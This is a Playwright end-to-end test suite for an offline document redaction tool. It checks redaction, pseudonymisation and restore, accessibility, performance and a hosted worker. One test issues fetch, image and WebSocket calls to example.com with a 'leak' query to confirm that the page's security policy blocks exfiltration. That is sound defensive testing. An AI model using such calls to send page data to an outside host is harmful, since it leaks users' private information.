// End-to-end tests of the built page, opened from disk with the network blocked. Run: npm run build && npx playwright test
import { test, expect, type Page, type BrowserContext } from '@playwright/test';
import path from 'node:path';
import fs from 'node:fs';
import http from 'node:http';
import { unzipSync, strFromU8 } from 'fflate';
import AxeBuilder from './axe.ts';

const ROOT = path.resolve(import.meta.dirname, '../../..');
const SINGLE = 'file://' + path.join(ROOT, 'dist/local-redact-engine.html');
const FIX = (f: string) => path.join(ROOT, 'app/test/fixtures', f);
const SAMPLE = 'Priya Raman (priya.raman@example.com, 07700 900452) works at Halcyon Robotics Ltd in Leeds. Her NI number is QQ 12 34 56 C. She called twice.';

/** Blocks and records every network request: the app must make none (file:, blob: and data: are not network). */
async function offline(ctx: BrowserContext) {
  const net: string[] = [];
  await ctx.route(/^(https?|wss?):/, r => { net.push(r.request().url()); return r.abort(); });
  return net;
}
async function ready(page: Page) {
  await expect(page.locator('html')).toHaveAttribute('data-model', 'ready', { timeout: 120_000 });
}
/** Presses Redact and waits for the result view. */
async function run(page: Page) {
  await page.click('#go');
  await expect(page.locator('#result')).toBeVisible({ timeout: 180_000 });
}
async function redactText(page: Page, text: string) { await page.fill('#paste', text); await run(page); }

test.describe('single file, opened from disk', () => {
  let net: string[];
  test.beforeEach(async ({ context, page }) => { net = await offline(context); page.on('dialog', d => d.accept()); });   // the leave-page prompt
  test.afterEach(() => expect(net, 'network requests').toEqual([]));

  test('interface first; paste, Redact, a clear finished state', async ({ page }) => {
    const t0 = Date.now();
    await page.goto(SINGLE, { waitUntil: 'commit' });
    await expect(page.locator('#paste')).toBeVisible();
    const visible = Date.now() - t0;
    await page.click('#go');                                                  // nothing added yet: it says what to do
    await expect(page.locator('#ask')).toHaveText('Paste text or add a file first.');
    await expect(page.locator('#paste')).toBeFocused();
    await redactText(page, SAMPLE);
    await expect(page.locator('#done-title')).toHaveText('Redacted. 6 details removed from 1 document.');
    const s = await page.locator('#done-sub').textContent();
    expect(s).toContain('1 person'); expect(s).toContain('1 organisation'); expect(s).toContain('1 ID number');
    await expect(page.locator('#docs')).toContainText('PERSON_1');
    console.log(`interface visible in ${visible} ms; result in ${Date.now() - t0} ms`);
  });

  test('every format, OCR, chips, export zip', async ({ page }) => {
    await page.goto(SINGLE);
    await page.setInputFiles('#pick', ['memo.docx', 'staff.xlsx', 'board.pptx', 'letter.pdf', 'scan.pdf', 'scan.png', 'clients.csv', 'notes.md'].map(FIX));
    await page.setInputFiles('#pick', [{ name: 'virus.exe', mimeType: 'application/octet-stream', buffer: Buffer.from('MZ') }]);
    await expect(page.locator('#chips .chip')).toHaveCount(9);
    await expect(page.locator('#chips .chip.error')).toContainText('can’t be read');
    await run(page);
    await expect(page.locator('#docs')).toContainText('hidden sheet');
    await expect(page.locator('#docs')).toContainText('virus.exe');
    const dl = page.waitForEvent('download'); await page.click('#dl-all');
    const zip = unzipSync(fs.readFileSync(await (await dl).path()));
    const names = Object.keys(zip).sort();
    expect(names).toEqual(['document-1.md', 'document-2.md', 'document-3.md', 'document-4.md', 'document-5.md', 'document-6.md', 'document-7.md', 'document-8.md']);
    const all = names.map(n => strFromU8(zip[n])).join('\n');
    for (const secret of ['Harriet Okonjo', 'harriet.okonjo@example.co.uk', 'QQ 12 34 56 C', '943 476 5919', 'Eleanor Whitcombe', '20-45-67', '07700 900123'])
      expect(all, secret).not.toContain(secret);
    expect(all).toMatch(/\[PERSON_1\]/);
  });

  test('extras: off by default, suggested in context, one click to add', async ({ page }) => {
    await page.goto(SINGLE);
    await redactText(page, 'The CFO Priya Raman approved £2m, £40,000 and £1,250 on 3 March 2026.');
    await expect(page.locator('#docs')).toContainText('£2m');
    await page.click('text=Redact money amounts');
    await expect(page.locator('#docs')).not.toContainText('£2m');
    await page.click('#edit'); await page.click('#opts-btn');
    await expect(page.locator('#opts-sum')).toHaveText('Money');
    await expect(page.locator('.toggle[data-extra=MONEY]')).toHaveAttribute('aria-pressed', 'true');
    await page.click('.toggle[data-extra=MONEY]');
    await expect(page.locator('.toggle[data-extra=MONEY]')).toHaveAttribute('aria-pressed', 'false');
  });

  test('Always and Never redact: chips, pasted lists, remembered only when asked', async ({ page }) => {
    await page.goto(SINGLE);
    await page.click('#opts-btn');
    await page.locator('#always-in').focus();
    await page.evaluate(() => { const d = new DataTransfer(); d.setData('text/plain', 'Kestrel\nArden Vale; Bramble'); document.querySelector('#always-in')!.dispatchEvent(new ClipboardEvent('paste', { clipboardData: d, bubbles: true, cancelable: true })); });
    await expect(page.locator('#always .term')).toHaveCount(3);
    await page.fill('#never-in', 'Halcyon Robotics Ltd'); await page.press('#never-in', 'Enter');
    await redactText(page, 'Project Kestrel with Halcyon Robotics Ltd near Arden Vale.');
    await expect(page.locator('#docs')).toContainText('with Halcyon Robotics Ltd near');
    await expect(page.locator('#docs')).not.toContainText('Kestrel');
    await page.reload();
    await expect(page.locator('#always .term')).toHaveCount(0);       // session only by default
    await page.click('#opts-btn');
    await page.fill('#always-in', 'Kestrel'); await page.press('#always-in', 'Enter');
    await page.check('#remember', { force: true });
    await page.reload();
    await expect(page.locator('#always .term')).toHaveText([/Kestrel/]);
    await expect(page.locator('#opts-sum')).toHaveText('1 always');
    await page.click('#opts-btn'); await page.uncheck('#remember', { force: true });
    await page.reload();
    await expect(page.locator('#always .term')).toHaveCount(0);
  });

  test('pseudonymise: originals kept in this browser, encrypted; Download never waits; Restore needs no key; a key file (no passphrase) still works', async ({ page }) => {
    await page.goto(SINGLE);
    await page.click('.mode[data-mode=pseudonymise]');
    await redactText(page, SAMPLE);
    await expect(page.locator('#dl-all')).toBeEnabled();
    const docDl = page.waitForEvent('download'); await page.click('#dl-all');
    const redacted = fs.readFileSync(await (await docDl).path(), 'utf8');
    expect(redacted).not.toContain('Priya');
    await expect.poll(() => page.evaluate(() => localStorage.getItem('local-redact-engine:kept'))).toBeTruthy();
    expect(await page.evaluate(() => JSON.stringify(localStorage))).not.toContain('Priya');     // not in plain text
    // the optional key file, for another device or the skill
    const keyDl = page.waitForEvent('download'); await page.click('#keycard button:has-text("Save key file")');
    const keyPath = await (await keyDl).path(); expect(JSON.parse(fs.readFileSync(keyPath, 'utf8')).format).toBe('local-redact-engine-key-data');
    // A later visit: an AI answer that reformats placeholders and invents one, restored with no key
    const answer = redacted.replace('[PERSON_1]', '[Person 1]') + '\n\n[PERSON_1]\'s manager is [PERSON_9].';
    await page.reload();
    await page.click('#t-restore');
    await page.fill('#rpaste', answer);
    await page.click('#rgo');
    let out = (await page.locator('#rout .restored').textContent())!;
    expect(out).toContain('Priya Raman (priya.raman@example.com, 07700 900452) works at Halcyon Robotics Ltd');
    expect(out).toContain("Priya Raman's manager is [PERSON_9]");
    await expect(page.locator('#rout .restored mark.unknown')).toHaveText(['[PERSON_9]']);       // marked, as are the values put back
    await expect(page.locator('#rout .restored mark:not(.unknown)').first()).toHaveText('Priya Raman');
    // Forget clears them; the key file still restores, with no passphrase
    await page.click('#rback'); await page.click('#forget');
    expect(await page.evaluate(() => localStorage.getItem('local-redact-engine:kept'))).toBeNull();
    await page.click('#rgo');
    await expect(page.locator('#rask')).toContainText('Add the key file');
    await page.setInputFiles('#rpick', { name: 'redaction-key.lre-key', mimeType: 'application/json', buffer: fs.readFileSync(keyPath) });
    await expect(page.locator('#rchips')).toContainText('entries');
    await page.click('#rgo');
    out = (await page.locator('#rout .restored').textContent())!;
    expect(out).toContain('Priya Raman (priya.raman@example.com, 07700 900452)');
  });

  test('kept originals: numbering carries on after a reload; Forget on the result screen clears them for good', async ({ page }) => {
    await page.goto(SINGLE);
    await page.click('.mode[data-mode=pseudonymise]');
    await redactText(page, 'Priya Raman called.');
    await expect.poll(() => page.evaluate(() => localStorage.getItem('local-redact-engine:kept'))).toBeTruthy();
    const asked = page.waitForEvent('dialog');                              // nothing downloaded or copied: the browser asks first
    await page.reload();
    expect((await asked).type()).toBe('beforeunload');
    await redactText(page, 'Tomasz Wilk met Priya Raman.');                   // the mode is remembered
    await expect(page.locator('.doctext')).toHaveText('PERSON_2 met PERSON_1.');
    await expect(page.locator('#keycard')).toContainText('Kept since');
    await page.click('#keycard button:has-text("Forget")');
    await expect(page.locator('#keycard')).toContainText('Originals forgotten');
    await page.waitForTimeout(800);                                         // longer than the save delay
    expect(await page.evaluate(() => localStorage.getItem('local-redact-engine:kept'))).toBeNull();
  });

  test('pasting redacted text offers Restore instead', async ({ page }) => {
    await page.goto(SINGLE);
    await page.fill('#paste', 'Ask [PERSON_1] to email [EMAIL_1] today.');
    await page.click('#offer >> text=Restore it instead');
    await expect(page.locator('#restore')).toBeVisible();
    await expect(page.locator('#rpaste')).toHaveValue(/\[PERSON_1\]/);
  });

  test('Review: click a highlight to keep it, click a word to redact it', async ({ page }) => {
    await page.goto(SINGLE);
    await redactText(page, SAMPLE);
    await page.click('#review');
    await page.locator('#viewer-body mark', { hasText: 'Leeds' }).click();
    await expect(page.locator('#viewer-body mark', { hasText: 'Leeds' })).toHaveCount(0);
    await expect(page.locator('#viewer-status')).toContainText('Kept “Leeds” in every document.');
    await page.click('#viewer-status >> text=Undo');
    await expect(page.locator('#viewer-body mark', { hasText: 'Leeds' })).toHaveCount(1);
    await page.locator('#viewer-body mark', { hasText: 'Leeds' }).click();
    // one tab stop for every highlight; arrow keys move between them
    await expect(page.locator('#viewer-body mark[tabindex="0"]')).toHaveCount(1);
    await page.locator('#viewer-body mark').first().focus(); await page.keyboard.press('ArrowRight');
    await expect(page.locator('#viewer-body mark').nth(1)).toBeFocused();
    const at = await page.locator('#viewer-body').evaluate(el => {
      const w = [...el.querySelectorAll('.w')].find(s => s.textContent!.includes('twice'))!, n = w.firstChild!, i = n.textContent!.indexOf('twice');
      const r = document.createRange(); r.setStart(n, i + 1); r.setEnd(n, i + 3); const b = r.getBoundingClientRect();
      return { x: b.x + b.width / 2, y: b.y + b.height / 2 };
    });
    await page.mouse.click(at.x, at.y);
    await expect(page.locator('#viewer-body mark', { hasText: 'twice' })).toHaveCount(1);
    await page.click('#viewer [data-close]');
    await expect(page.locator('#docs')).toContainText('Leeds');
    await expect(page.locator('#docs')).not.toContainText('twice');
  });

  test('footer: GitHub and author links, notices', async ({ page }) => {
    await page.goto(SINGLE);
    await expect(page.locator('#offline')).toBeHidden();                     // opened from disk: it already is the file
    const author = JSON.parse(fs.readFileSync(path.join(ROOT, 'package.json'), 'utf8')).config.author;
    await expect(page.locator('footer a.name')).toHaveAttribute('href', author);
    for (const a of await page.locator('a[href^="http"]:not(.name)').all()) {
      expect(await a.getAttribute('href')).toMatch(/^https:\/\/github\.com\/[\w.-]+\/[\w.-]+$/);
      expect(await a.getAttribute('rel')).toBe('noopener noreferrer');
    }
    await expect(page.locator('footer')).toContainText('Jamie Ball');
    await expect(page.locator('footer')).toContainText('Apache-2.0');
  });

  test('theme: follows the system from the first paint; the footer switch is remembered; switching back follows the system', async ({ page }) => {
    const box = () => page.evaluate(() => getComputedStyle(document.querySelector('.box')!).backgroundColor);
    const stored = () => page.evaluate(() => localStorage.getItem('local-redact-engine:theme'));
    await page.emulateMedia({ colorScheme: 'dark' });
    await page.goto(SINGLE, { waitUntil: 'commit' }); await expect(page.locator('.box')).toBeVisible();
    expect(await box()).toBe('rgb(33, 31, 68)');                             // dark from CSS alone, before any script
    await expect(page.locator('footer #theme')).toHaveAttribute('aria-label', 'Switch to light theme');
    await page.click('#theme');
    expect(await box()).toBe('rgb(255, 255, 255)'); expect(await stored()).toBe('light');
    await page.reload(); await expect(page.locator('.box')).toBeVisible();
    expect(await box()).toBe('rgb(255, 255, 255)');                          // applied in <head>, before the first paint
    await page.click('#theme');                                              // back to the system's own theme: forgotten
    expect(await box()).toBe('rgb(33, 31, 68)'); expect(await stored()).toBeNull();
    await page.emulateMedia({ colorScheme: 'light' });
    expect(await box()).toBe('rgb(255, 255, 255)');
    await expect(page.locator('#theme')).toHaveAttribute('aria-label', 'Switch to dark theme');
  });

  test('exfiltration attempts from inside the page are blocked by the security policy', async ({ page }) => {
    await page.goto(SINGLE);
    const r = await page.evaluate(async () => {
      const out: Record<string, string> = {};
      try { await fetch('https://example.com/?leak=1'); out.fetch = 'allowed'; } catch { out.fetch = 'blocked'; }
      out.img = await new Promise(res => { const i = new Image(); i.onload = () => res('allowed'); i.onerror = () => res('blocked'); i.src = 'https://example.com/p.png'; setTimeout(() => res('blocked'), 3000); });
      try { const ws = new WebSocket('wss://example.com'); out.ws = await new Promise(res => { ws.onopen = () => res('allowed'); ws.onerror = () => res('blocked'); setTimeout(() => res('blocked'), 3000); }); } catch { out.ws = 'blocked'; }
      return out;
    });
    expect(r).toEqual({ fetch: 'blocked', img: 'blocked', ws: 'blocked' });
    net.length = 0;   // the attempts above never left the page (CSP), but some engines report the blocked request to the route
  });

  test('accessibility: no WCAG 2.2 A/AA violations, both themes, every state', async ({ page }) => {
    await page.goto(SINGLE);
    await page.click('#opts-btn');
    const check = async (where: string) => {
      const res = await new AxeBuilder(page).withTags(['wcag2a', 'wcag2aa', 'wcag21a', 'wcag21aa', 'wcag22aa']).analyze();
      expect(res.violations.map(v => `${where}: ${v.id} ${v.nodes.map(n => n.target).join(' ')}`)).toEqual([]);
    };
    await page.fill('#always-in', 'Kestrel'); await page.press('#always-in', 'Enter');
    for (const t of ['light', 'dark']) { await page.evaluate(t => (document.documentElement.dataset.theme = t), t); await page.waitForTimeout(400); await check(`compose ${t}`); }
    await page.click('.mode[data-mode=pseudonymise]');
    await redactText(page, SAMPLE);
    for (const t of ['light', 'dark']) { await page.evaluate(t => (document.documentElement.dataset.theme = t), t); await page.waitForTimeout(400); await check(`result ${t}`); }
    await page.click('#review'); await check('review');
  });
});

test.describe('hosted: deploy/cloudflare/worker.js with a stand-in for R2', () => {
  let server: http.Server, base = '';
  test.beforeAll(async () => {
    const worker = (await import('../../../deploy/cloudflare/worker.js')).default;
    const bucket: Record<string, Buffer> = { 'local-redact-engine.html': fs.readFileSync(path.join(ROOT, 'dist/local-redact-engine.html')), SHA256SUMS: fs.readFileSync(path.join(ROOT, 'dist/SHA256SUMS')) };
    const env = { PAGE: { get: async (key: string, { onlyIf }: { onlyIf: Headers }) => {
      const body = bucket[key], httpEtag = `"${key.length}-${body?.length}"`;
      return !body ? null : onlyIf.get('if-none-match') === httpEtag ? { httpEtag } : { httpEtag, body };
    } } };
    server = http.createServer(async (req, res) => {
      const r: Response = await worker.fetch(new Request(base + req.url, { method: req.method, headers: req.headers as Record<string, string> }), env);
      res.writeHead(r.status, Object.fromEntries(r.headers)); res.end(r.body ? Buffer.from(await r.arrayBuffer()) : undefined);
    });
    await new Promise<void>(ok => server.listen(0, '127.0.0.1', ok));
    base = `http://127.0.0.1:${(server.address() as { port: number }).port}`;
  });
  test.afterAll(() => server.close());

  test('offers itself as a file to use offline; makes no other requests', async ({ page, request }) => {
    const urls: string[] = []; page.on('request', r => urls.push(r.url()));
    await page.goto(base + '/');
    const link = page.locator('#offline');
    await expect(link).toBeVisible(); await expect(link).toHaveText(/^Download to use offline \(\d+ MB\)$/);
    const [dl] = await Promise.all([page.waitForEvent('download'), link.click()]);
    expect(dl.suggestedFilename()).toBe('local-redact-engine.html');
    expect(fs.statSync((await dl.path())!).size).toBe(fs.statSync(path.join(ROOT, 'dist/local-redact-engine.html')).size);
    expect(urls.filter(u => !u.startsWith('blob:') && !u.startsWith('data:'))).toEqual([base + '/']);   // the page itself, nothing else (the download is the browser's)
    expect(await (await request.get(base + '/SHA256SUMS')).text()).toBe(fs.readFileSync(path.join(ROOT, 'dist/SHA256SUMS'), 'utf8'));
    expect((await request.post(base + '/')).status()).toBe(405);
  });
});

test.describe('performance budgets, Chromium', () => {
  test.skip(({ browserName }) => browserName !== 'chromium', 'CPU throttling needs Chromium');
  test('budgets', async ({ page, context }) => {
    await offline(context);
    const cdp = await context.newCDPSession(page);
    await cdp.send('Emulation.setCPUThrottlingRate', { rate: Number(process.env.CPU_SLOWDOWN || 1) });
    const t0 = Date.now();
    await page.goto(SINGLE, { waitUntil: 'commit' }); await expect(page.locator('#paste')).toBeVisible();
    const ui = Date.now() - t0;
    await ready(page); const detector = Date.now() - t0;
    const words = fs.readFileSync(FIX('notes.md'), 'utf8').split(/\s+/);
    const text = Array.from({ length: 500 }, (_, i) => words[i % words.length]).join(' ');
    let t = Date.now(); await redactText(page, text); const page500 = Date.now() - t;
    await page.click('#again');
    t = Date.now(); await page.setInputFiles('#pick', FIX('scan.pdf')); await run(page); const scan = Date.now() - t;
    const mem = await page.evaluate(() => (performance as any).memory?.usedJSHeapSize / 1e6);
    console.log(JSON.stringify({ slowdown: Number(process.env.CPU_SLOWDOWN || 1), uiMs: ui, detectorMs: detector, page500Ms: page500, scanMs: scan, heapMB: Math.round(mem) }));
    // CPU throttling slows the page's main thread but hardly the workers, so budgets are checked unthrottled (CPU_SLOWDOWN=1)
    expect(ui).toBeLessThan(500);
    expect(detector).toBeLessThan(10_000);
    expect(scan).toBeLessThan(8_000);
    expect(mem).toBeLessThan(2_000);
    expect(page500).toBeLessThan(10_000);      // a 500-word page in 10 s or less
  });
});
